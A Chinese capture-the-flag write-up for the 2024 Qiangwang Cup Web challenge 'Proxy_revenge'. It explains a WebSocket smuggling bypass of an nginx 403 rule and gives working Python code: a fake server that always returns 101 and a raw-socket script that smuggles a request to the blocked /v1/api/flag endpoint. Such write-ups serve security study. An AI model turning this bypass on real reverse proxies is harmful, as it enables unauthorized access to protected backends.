---
赛事: 强网杯（第八届）
年份: 2024
阶段: 初赛（线上赛，2024-11-02 起，赛程 32 小时）
题目: Proxy_revenge
方向: Web
来源: https://github.com/CTF-Archives/2024-qwbs8, https://jaspersec.top/posts/357825894.html, https://blog.yllhwa.com/qwb-2024-proxy-revenge-wp/
抓取时间: 2026-12-13
完整度: 完整
---

# Proxy_revenge（Web · 强网杯 2024 初赛）

## 题面

> Proxy what you want but encrypted

## 分析

Proxy 的加强版：这次 v1 是真的被 nginx 拦了，且响应「加密」。但 `proxy.conf` 里 v2 的转发配置有问题 —— `Upgrade` / `Connection` 头**原样转发不做限制**，于是可以打 **WebSocket smuggling**（符合 PortSwigger 那篇 WebSocket smuggling 里的 *Scenario 2: nginx smuggle*）。

漏洞原理：client 在头里带 `Upgrade`、`Connection: Upgrade` 发请求，若 backend 返回 **101 Switching Protocols**，反向代理就会在这条 TCP 上把 client 与 backend 直连成 socket 隧道。此后经这条隧道发的请求**不经过 nginx 的 location 匹配**，直接打到 backend 的 `/v1/api/flag`。


### 环境配置（proxy.conf，泄漏/复现拿到）

```
server {
    listen 8000;

    location ~ /v1 {
        return 403;
    }

    location ~ /v2 {
        proxy_pass http://localhost:8769;
        proxy_http_version 1.1;
        proxy_set_header Host $host;
        proxy_set_header X-Real-IP $remote_addr;
        proxy_set_header Upgrade $http_upgrade;
        proxy_set_header Connection $connection_upgrade;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
    }
}
```


## 利用步骤

**① 起一个永远返回 101 的假 backend**（用来触发隧道）：

```
import http.server

class SimpleHTTPRequestHandler(http.server.BaseHTTPRequestHandler):
 def do_GET(self):
        self.send_response(101)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        self.wfile.write(b'HTTP Status 101 - Switching Protocols')

server_address = ('0.0.0.0', 5000)
httpd = http.server.HTTPServer(server_address, SimpleHTTPRequestHandler)

print("Server running on http://0.0.0.0:5000/")
httpd.serve_forever()
```


**② 用同一个 socket 连发两段请求**：先 `POST /v2/api/proxy` 带 `Upgrade: websocket` 指向我们那个 101 server（隧道建立），紧接着在同一 socket 上发 `POST /v1/api/flag`（此时已绕过 nginx 的 403）：

```
import socket

target = "http://localhost:5870"

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('localhost', 5870))

content = '{"url": "http://192.168.0.191:5000", "method": "GET"}'
payload = f"""POST /v2/api/proxy HTTP/1.1
Host: localhost:5870
Upgrade: websocket
Connection: Upgrade
Content-Length: {len(content)}
Content-Type: application/json

{content}
"""
s.send(payload.encode())
print(s.recv(1024))
payload = f"""POST /v1/api/flag HTTP/1.1
Host: localhost:5870
Content-Length: {len(content)}
Content-Type: application/json

{content}
"""
s.send(payload.encode())
print(s.recv(1024))
```


作者备注：实测**不需要**绕它那层加密，直接 smuggle 打 v1 即可；思路参考 L3H（yllhwa）的 WP。


## flag

公开题解未贴 flag 明文。
